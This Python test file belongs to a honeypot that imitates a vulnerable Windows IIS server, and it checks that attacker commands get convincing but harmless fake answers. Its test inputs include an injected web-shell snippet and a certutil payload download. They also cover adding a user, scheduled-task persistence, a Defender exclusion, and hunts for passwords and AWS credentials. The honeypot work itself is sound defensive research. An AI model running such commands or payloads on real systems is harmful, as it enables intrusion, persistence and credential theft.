"""The pretend Windows server: what it answers, what it records, and the limits that keep it harmless.

Request shapes are rebuilt from the structure of the ones seen on the live sensor, with the strings that
name a scripting host built from fragments."""
import asyncio
import json
import os
import re
import tempfile
import time
import unittest

from uninvited import personas, screen, winshell
from uninvited.core import Knock
from uninvited.listeners import IisListener
from uninvited.store import Store
from tests.test_nemesiis import injected, parsed, raw_of

SHELL = "CreateObject(<WScript" + ".Shell>).Exec(HttpContext.Current.Request.Headers(<X-Cmd>))"
RUN = injected(["Dim o=" + SHELL, "r.Write(o.StdOut.ReadAll())"])
CHECK = injected(["Dim r=HttpContext.Current.Response", "r.Write(<NEMESIIS-R>)", "r.Write(<CE:>)",
                  "r.Write(System.Environment.MachineName)", "r.Headers(<X-NemesIIS>)=<450d68c7>"])


def ask(cmd, peer="198.51.100.9", now=1000.0, path=RUN):
    return winshell.respond("GET " + path + " HTTP/1.1", {"x-cmd": cmd}, peer, now)


class ShellTests(unittest.TestCase):
    def setUp(self):
        winshell.SESSIONS.items.clear()

    def out(self, cmd, **kw):
        return ask(cmd, **kw).body

    def test_the_basics_answer_as_one_machine(self):
        self.assertEqual(self.out("whoami"), "iis apppool\\defaultapppool\r\n")
        self.assertEqual(self.out("hostname"), "SRV-WEB04\r\n")       # as the machine is named, not lower-cased
        self.assertIn("10.20.4.17", self.out("ipconfig"))
        self.assertIn("w3wp.exe", self.out("tasklist"))
        self.assertIn("Windows Server 2019", self.out("systeminfo"))
        self.assertIn("SeImpersonatePrivilege", self.out("whoami /priv"))

    def test_chains_pipes_and_wrappers_are_read_like_cmd_does(self):
        self.assertEqual(self.out("cmd /c hostname & whoami"), "SRV-WEB04\r\niis apppool\\defaultapppool\r\n")
        self.assertEqual(self.out("cmd.exe /c \"hostname\""), "SRV-WEB04\r\n")
        self.assertEqual(self.out("nosuch && hostname").count("SRV-WEB04"), 0)      # && stops after a failure
        self.assertIn("SRV-WEB04", self.out("nosuch || hostname"))
        self.assertEqual(self.out("ipconfig | findstr IPv4").strip(), "IPv4 Address. . . . . . . . . . . : 10.20.4.17")
        self.assertEqual(self.out("whoami 2>&1"), "iis apppool\\defaultapppool\r\n")

    def test_the_gaps_a_real_visitor_hit_are_closed(self):
        """A visitor's second pass showed what a script notices: for loops, %VARS%, stderr, tasklist filters."""
        # 2>nul hides the error side only, so a repeat md prints nothing, and a plain one still complains
        self.out("cmd /c md C:\\ProgramData\\WinHost")
        self.assertEqual(self.out("cmd /c md C:\\ProgramData\\WinHost 2>nul"), "")
        self.assertIn("already exists", self.out("cmd /c md C:\\ProgramData\\WinHost"))
        # %ProgramFiles% is expanded, so the unquoted space breaks the path the way it does on a real box
        self.assertEqual(self.out("%ProgramFiles%\\Windows Defender\\MpCmdRun.exe -AddExclusion").splitlines()[0],
                         "'C:\\Program' is not recognized as an internal or external command,")
        # the dot is printed by `echo .` and a blank line comes from `echo.`
        self.assertEqual(self.out("echo ."), ".\r\n")
        self.assertEqual(self.out("echo."), "\r\n")
        # tasklist honours /nh and /fi
        self.assertEqual(self.out('tasklist /nh /fi "imagename eq certutil.exe"'),
                         "INFO: No tasks are running which match the specified criteria.\r\n")
        one = self.out('tasklist /nh /fi "imagename eq w3wp.exe"')
        self.assertTrue(one.startswith("w3wp.exe") and "Image Name" not in one)
        # taskkill says what happened, and 2>nul hides the failure
        self.assertIn("not found", self.out("taskkill /f /im certutil.exe"))
        self.assertEqual(self.out("taskkill /f /im certutil.exe 2>nul"), "")
        # for: a file that is not there is an empty size, a file the visitor wrote has the real one
        loop = 'for %f in ("C:\\ProgramData\\WinHost\\a.bin") do @if "%~zf" EQU "3" (echo SIZE_OK) else (echo .)'
        self.assertEqual(self.out(loop).strip(), ".")
        self.out("echo a>C:\\ProgramData\\WinHost\\a.bin")
        self.assertEqual(self.out(loop).strip(), "SIZE_OK")
        self.assertEqual(self.out("for /l %i in (1,1,3) do @echo n%i").split(), ["n1", "n2", "n3"])
        # move and copy have effects and answer
        self.assertIn("1 file(s) moved", self.out("move /y C:\\ProgramData\\WinHost\\a.bin C:\\ProgramData\\WinHost\\b.bin"))
        self.assertIn("cannot find", self.out("move C:\\ProgramData\\WinHost\\a.bin C:\\x.bin"))
        self.assertIn("b.bin", self.out("dir C:\\ProgramData\\WinHost"))
        # a caret keeps a & or > as text, as in a line an attacker echoes into a script
        self.out("echo del x 2^>nul ^& del y>C:\\ProgramData\\WinHost\\r.bat")
        self.assertEqual(self.out("type C:\\ProgramData\\WinHost\\r.bat").strip(), "del x 2>nul & del y")
        # wmic process call create reports a process id and runs nothing
        self.assertIn("ReturnValue = 0;", self.out('wmic process call create "cmd /c del x"'))
        # ping honours -n and answers a loopback like one
        self.assertEqual(self.out("ping -n 2 127.0.0.1").count("Reply from"), 2)

    def test_the_staging_probe_seen_in_the_wild_gets_its_proof_back(self):
        # A real visitor sent this over and over and never got the word back, so it never went further.
        probe = ("cmd /c md C:\\ProgramData\\WinHost 2>nul & attrib +h C:\\ProgramData\\WinHost 2>nul & "
                 "echo x>C:\\ProgramData\\WinHost\\p.tmp 2>nul & if exist C:\\ProgramData\\WinHost\\p.tmp (echo DIRA_OK) "
                 "else (echo NO) & del /f /q C:\\ProgramData\\WinHost\\p.tmp 2>nul")
        self.assertEqual(self.out(probe).strip(), "DIRA_OK")
        # the same probe in the shape without parentheses
        again = ("cmd /c md C:\\ProgramData\\WinHost 2>nul & echo x>C:\\ProgramData\\WinHost\\p.tmp 2>nul & "
                 "if exist C:\\ProgramData\\WinHost\\p.tmp echo DIRA_OK & del /f /q C:\\ProgramData\\WinHost\\p.tmp 2>nul")
        self.assertEqual(self.out(again, peer="198.51.100.20").strip(), "DIRA_OK")
        # the file was deleted again and the folder stays
        self.assertIn("cannot find", self.out("type c:\\programdata\\winhost\\p.tmp"))
        self.assertIn("winhost", self.out("dir /a c:\\programdata").lower())          # the probe hid it, so a plain dir leaves it out

    def test_if_exist_picks_the_right_side_and_not_exist_flips_it(self):
        self.assertEqual(self.out("if exist c:\\windows\\win.ini (echo yes) else (echo no)").strip(), "yes")
        self.assertEqual(self.out("if exist c:\\nothing.txt (echo yes) else (echo no)").strip(), "no")
        self.assertEqual(self.out("if not exist c:\\nothing.txt echo gone").strip(), "gone")
        self.assertEqual(self.out("if exist c:\\nothing.txt echo yes").strip(), "")
        self.assertEqual(self.out("if exist c:\\windows\\win.ini (echo a & echo b)").split(), ["a", "b"])

    def test_deleting_an_invented_file_hides_it_for_that_visitor_only(self):
        self.out("del c:\\windows\\win.ini")
        self.assertIn("cannot find", self.out("type c:\\windows\\win.ini"))
        self.assertIn("fonts", self.out("type c:\\windows\\win.ini", peer="198.51.100.88"))

    def test_a_file_written_in_a_session_can_be_read_back_and_other_sessions_do_not_see_it(self):
        self.out("echo hello > c:\\windows\\temp\\a.txt")
        self.assertEqual(self.out("type c:\\windows\\temp\\a.txt"), "hello\r\n")
        self.assertIn("cannot find", self.out("type c:\\windows\\temp\\a.txt", peer="198.51.100.77"))

    def test_the_folder_changes_and_dir_lists_what_is_there(self):
        self.out("cd c:\\inetpub\\wwwroot")
        listing = self.out("dir")
        self.assertIn("web.config", listing)
        self.assertIn("Directory of C:\\INETPUB\\WWWROOT", listing)
        self.assertIn("cannot find", self.out("cd c:\\nowhere"))

    def test_a_hunt_for_secrets_finds_the_planted_ones_and_is_marked(self):
        r = ask("findstr /si password c:\\inetpub\\wwwroot\\*.config")
        self.assertIn(winshell.DB_PASSWORD, r.body)
        self.assertTrue(r.steps[0]["honey"])
        self.assertFalse(ask("hostname").steps[0]["honey"])
        self.assertIn(winshell.VALIDATION_KEY[:16], self.out("type c:\\inetpub\\wwwroot\\web.config"))

    def test_an_unknown_command_is_not_recognized(self):
        self.assertIn("is not recognized", self.out("frobnicate now"))

    def test_downloaders_and_persistence_answer_success_and_do_nothing(self):
        fetch = "cert" + "util -urlcache -f http://93.184.216.34/a.bin a.bin"
        self.assertIn("completed successfully", self.out(fetch))
        self.assertIn("completed successfully", self.out("net user x y /add"))
        self.assertIn("successfully", self.out("schtasks /create /tn x /tr y /sc daily"))

    def test_the_first_stage_check_gets_the_answer_a_vulnerable_server_gives(self):
        r = winshell.respond("GET " + CHECK + " HTTP/1.1", {}, "198.51.100.9", 1000.0)
        self.assertEqual(r.body, "NEMESIIS-RCE:SRV-WEB04")
        self.assertEqual(r.headers, [("X-NemesIIS", "450d68c7")])
        self.assertEqual(r.steps, [])

    def test_a_header_the_code_echoes_back_is_echoed(self):
        path = injected(["Dim r=HttpContext.Current.Response",
                         "r.Write(<NEMESIIS-RCE:> & HttpContext.Current.Request.Headers(<X-NT>) & <:> & System.Environment.MachineName)"])
        r = winshell.respond("GET " + path + " HTTP/1.1", {"x-nt": "ab12"}, "198.51.100.9", 1000.0)
        self.assertEqual(r.body, "NEMESIIS-RCE:ab12:SRV-WEB04")

    def test_a_response_header_cannot_carry_a_line_break_or_a_second_header(self):
        path = injected(["Dim r=HttpContext.Current.Response", "r.Headers(<X-A>)=<ok%0d%0aSet-Cookie: bad=1>"])
        r = winshell.respond("GET " + path + " HTTP/1.1", {}, "198.51.100.9", 1000.0)
        for name, value in r.headers:
            self.assertNotRegex(name + value, r"[\r\n]")
            self.assertNotIn(":", value)

    def test_code_it_does_not_understand_is_answered_with_nothing(self):
        for path in ("/plain", "/x/Shared Sub New/End Sub", injected(["Dim x=1", "Foo.Bar(2)"])):
            r = winshell.respond("GET " + path + " HTTP/1.1", {}, "198.51.100.9", 1000.0)
            self.assertEqual((r.body, r.steps), ("", []))

    def test_every_answer_is_bounded(self):
        r = ask("echo " + "A" * 5000)
        self.assertLessEqual(len(r.steps[0]["cmd"]), winshell.MAX_COMMAND)
        self.assertLessEqual(len(r.body), winshell.MAX_OUTPUT)
        big = injected(["Dim r=HttpContext.Current.Response"] + ["r.Write(<%s>)" % ("B" * 900)] * 20)
        self.assertLessEqual(len(winshell.respond("GET " + big + " HTTP/1.1", {}, "x", 1.0).body), winshell.MAX_OUTPUT)
        many = injected(["Dim o=" + SHELL] * 10)
        self.assertLessEqual(len(winshell.respond("GET " + many + " HTTP/1.1", {"x-cmd": "hostname"}, "x", 1.0).steps),
                             winshell.MAX_STEPS)

    def test_a_session_is_capped_and_forgotten(self):
        for i in range(winshell.MAX_FILES + 8):
            self.out(f"echo x > c:\\windows\\temp\\f{i}.txt")
        self.assertLessEqual(len(winshell.SESSIONS.items["198.51.100.9"].files), winshell.MAX_FILES)
        for i in range(winshell.MAX_SESSIONS + 50):
            ask("hostname", peer=f"203.0.113.{i}", now=2000.0 + i)
        self.assertLessEqual(len(winshell.SESSIONS.items), winshell.MAX_SESSIONS)
        ask("echo a > c:\\windows\\temp\\z.txt", peer="198.51.100.200", now=1.0)
        later = ask("type c:\\windows\\temp\\z.txt", peer="198.51.100.200", now=1.0 + winshell.SESSION_TTL + 5)
        self.assertIn("cannot find", later.body)                 # an hour of quiet starts a new session

    def test_after_the_per_session_limit_it_goes_quiet(self):
        sess = winshell.SESSIONS.get("198.51.100.5", 1.0)
        sess.commands = winshell.MAX_COMMANDS_PER_SESSION
        self.assertEqual(self.out("hostname", peer="198.51.100.5", now=2.0), "")

    def test_the_module_can_reach_no_process_file_or_network(self):
        with open(winshell.__file__, encoding="utf-8") as fh:
            src = fh.read()
        for word in ("subprocess", "import os", "import socket", "import shutil", "__import__"):
            self.assertNotIn(word, src)
        for call in ("open", "eval", "exec", "compile"):
            self.assertIsNone(re.search(r"(?<![\w.\"'])" + call + r"\(", src), call)
        self.assertFalse(any(name in vars(winshell) for name in ("os", "subprocess", "socket", "shutil")))


class DecoyTests(unittest.TestCase):
    def setUp(self):
        winshell.SESSIONS.items.clear()

    def req(self, path, cmd=None):
        r = parsed(path, headers={"x-cmd": cmd} if cmd else {})
        r.peer = "198.51.100.30"
        return r

    def test_the_decoy_answers_the_check_and_records_the_command(self):
        reply, extra = personas.iis(self.req(CHECK), {})
        self.assertEqual(reply.body, b"NEMESIIS-RCE:SRV-WEB04")
        self.assertIn(("X-NemesIIS", "450d68c7"), reply.headers)
        self.assertEqual(extra["reply"], "NEMESIIS-RCE:SRV-WEB04")
        reply, extra = personas.iis(self.req(RUN, "whoami"), {})
        self.assertEqual(reply.body, b"iis apppool\\defaultapppool\r\n")
        self.assertEqual(extra["shell"][0]["cmd"], "whoami")
        json.dumps(extra)

    def test_shell_false_goes_back_to_an_empty_answer(self):
        reply, extra = personas.iis(self.req(RUN, "whoami"), {"shell": False})
        self.assertEqual(reply.body, b"")
        self.assertNotIn("shell", extra)

    def test_over_a_socket_the_attacker_reads_the_machine_name(self):
        sent: list[Knock] = []

        async def run():
            async def emit(k):
                sent.append(k)
            lst = IisListener({"port": 0}, emit, asyncio.Semaphore(4))
            server = await asyncio.start_server(lst._wrap, "127.0.0.1", 0)
            port = server.sockets[0].getsockname()[1]
            try:
                r, w = await asyncio.open_connection("127.0.0.1", port)
                w.write(raw_of(RUN, "GET", "X-Cmd: hostname\r\n"))
                await w.drain()
                data = await asyncio.wait_for(r.read(8192), 5)
                w.close()
            finally:
                server.close()
            return data

        data = asyncio.run(run())
        self.assertTrue(data.startswith(b"HTTP/1.1 200"))
        self.assertTrue(data.endswith(b"SRV-WEB04\r\n"))
        self.assertEqual(sent[0].detail["shell"][0]["cmd"], "hostname")
        self.assertEqual(sent[0].detail["emulated"], "nemesiis-vulnerable")


class ScreenTests(unittest.TestCase):
    def setUp(self):
        self.store = Store(os.path.join(tempfile.mkdtemp(), "t.db"))
        self.now = int(time.time())

    def tearDown(self):
        self.store.close()

    def visit(self, ip, ts, steps=(), reply="", proto="IIS", kind="attack"):
        k = Knock(proto, ip, 8086, ts=ts)
        k.iso, k.country, k.kind, k.isp = "RU", "Russia", kind, "Example Hosting"
        k.detail = {"exploit": "x", "emulated": "nemesiis-vulnerable", "shell": list(steps)}
        if reply:
            k.detail["reply"] = reply
        self.store.record(k)

    def step(self, cmd, out="ok", honey=False):
        return {"cmd": cmd, "out": out, "honey": honey}

    def test_nothing_yet_is_idle_and_empty(self):
        out = screen.build(self.store, True, self.now)
        self.assertEqual((out["state"], out["session"], out["commands"]), ("idle", None, 0))
        self.assertEqual(out["machine"]["host"], "SRV-WEB04")

    def test_the_latest_session_is_shown_in_order_and_live_while_recent(self):
        self.visit("198.51.100.1", self.now - 9000, [self.step("old")])
        self.visit("198.51.100.2", self.now - 100, [self.step("whoami", "iis apppool\\x")])
        self.visit("198.51.100.2", self.now - 60, [self.step("hostname", "srv", honey=True)])
        out = screen.build(self.store, True, self.now)
        self.assertEqual(out["state"], "live")
        self.assertEqual([x["cmd"] for x in out["session"]["lines"]], ["whoami", "hostname"])
        self.assertEqual((out["sessions"], out["commands"], out["honey"]), (2, 3, 1))
        self.assertEqual(out["session"]["ip"], "198.51.100.2")
        later = screen.build(self.store, True, self.now + 3600)
        self.assertEqual(later["state"], "idle")                     # nobody there: the last visit is replayed
        self.assertEqual(len(later["session"]["lines"]), 2)

    def test_a_long_gap_starts_a_new_session_for_the_same_host(self):
        self.visit("198.51.100.3", self.now - 7000, [self.step("early")])
        self.visit("198.51.100.3", self.now - 30, [self.step("late")])
        out = screen.build(self.store, True, self.now)
        self.assertEqual([x["cmd"] for x in out["session"]["lines"]], ["late"])
        self.assertEqual(out["sessions"], 2)

    def test_a_check_with_no_command_shows_what_it_was_told(self):
        self.visit("198.51.100.4", self.now - 10, [], reply="NEMESIIS-RCE:SRV-WEB04")
        line = screen.build(self.store, True, self.now)["session"]["lines"][0]
        self.assertEqual((line["check"], line["out"]), (True, "NEMESIIS-RCE:SRV-WEB04"))

    def test_commands_and_output_are_defanged_and_cut(self):
        link = "ht" + "tp://93.184.216.34/a.bin"
        self.visit("198.51.100.5", self.now - 10, [self.step("fetch " + link, "got " + link + " " + "z" * 900)])
        line = screen.build(self.store, True, self.now)["session"]["lines"][0]
        self.assertNotIn("http", line["cmd"] + line["out"])
        self.assertIn("hxxp://93[.]184[.]216[.]34/a[.]bin", line["cmd"])
        self.assertLessEqual(len(line["out"]), screen.SHOW_OUT)

    def test_the_funnel_narrows_at_each_step(self):
        self.visit("198.51.100.8", self.now - 20, [self.step("whoami")])
        self.visit("198.51.100.8", self.now - 10, [], reply="x")
        self.visit("198.51.100.9", self.now - 10, [], kind="research")
        f = screen.funnel(self.store, self.now)
        by = {s["key"]: s for s in f["steps"]}
        self.assertEqual((by["all"]["events"], by["all"]["hosts"]), (3, 2))
        self.assertEqual((by["attack"]["events"], by["attack"]["hosts"]), (2, 1))
        self.assertEqual((by["exploit"]["events"], by["shell"]["events"], by["shell"]["hosts"]), (2, 1, 1))
        counts = [s["events"] for s in f["steps"]]
        self.assertEqual(counts, sorted(counts, reverse=True))

    def linux(self, ip, ts, proto="SSH", steps=(), login=False, user="root"):
        k = Knock(proto, ip, 22, ts=ts, username=user)
        k.iso, k.country, k.kind, k.isp = "CN", "China", "attack", "Example Hosting"
        k.detail = {"emulated": "linux-shell", "shell": list(steps)}
        if login:
            k.detail["login"] = "accepted"
        self.store.record(k)

    def test_a_telnet_or_ssh_session_is_shown_on_its_own_machine(self):
        self.visit("198.51.100.1", self.now - 500, [self.step("whoami")])
        self.linux("203.0.113.7", self.now - 40, login=True)
        self.linux("203.0.113.7", self.now - 20, steps=[{"cmd": "uname -a", "out": "Linux mail", "honey": False, "prompt": "root@mail:~#"},
                                                         {"cmd": "cat /root/.aws/credentials", "out": "[default]", "honey": True,
                                                          "prompt": "root@mail:~#"}])
        out = screen.build(self.store, True, self.now)
        self.assertEqual(out["machine"]["host"], "mail")
        self.assertEqual(out["machine"]["prompt"], "root@mail:~#")
        self.assertEqual(out["state"], "live")
        lines = out["session"]["lines"]
        self.assertEqual([x["cmd"] for x in lines], ["", "uname -a", "cat /root/.aws/credentials"])
        self.assertEqual(lines[0]["out"], "login accepted: root (SSH)")
        self.assertEqual(lines[1]["prompt"], "root@mail:~#")
        self.assertEqual((out["commands"], out["honey"]), (3, 1))

    def test_one_host_on_both_machines_never_mixes_them_in_one_screen(self):
        self.visit("198.51.100.9", self.now - 60, [self.step("whoami")])
        self.linux("198.51.100.9", self.now - 20, steps=[{"cmd": "ls", "out": "x", "honey": False, "prompt": "root@mail:~#"}])
        out = screen.build(self.store, True, self.now)
        self.assertEqual(out["machine"]["host"], "mail")
        self.assertEqual([x["cmd"] for x in out["session"]["lines"]], ["ls"])

    def test_the_windows_machine_comes_back_when_it_is_the_latest(self):
        self.linux("203.0.113.7", self.now - 500, steps=[self.step("ls")])
        self.visit("198.51.100.2", self.now - 10, [self.step("whoami")])
        self.assertEqual(screen.build(self.store, True, self.now)["machine"]["host"], "SRV-WEB04")

    def test_commands_over_telnet_and_ssh_count_in_the_funnel(self):
        self.linux("203.0.113.7", self.now - 20, proto="TNET", steps=[self.step("ls")])
        by = {s["key"]: s for s in screen.funnel(self.store, self.now)["steps"]}
        self.assertEqual((by["shell"]["events"], by["shell"]["hosts"]), (1, 1))

    def test_research_scanners_are_left_out(self):
        self.visit("198.51.100.6", self.now - 10, [self.step("x")], kind="research")
        self.assertIsNone(screen.build(self.store, True, self.now)["session"])


if __name__ == "__main__":
    unittest.main()
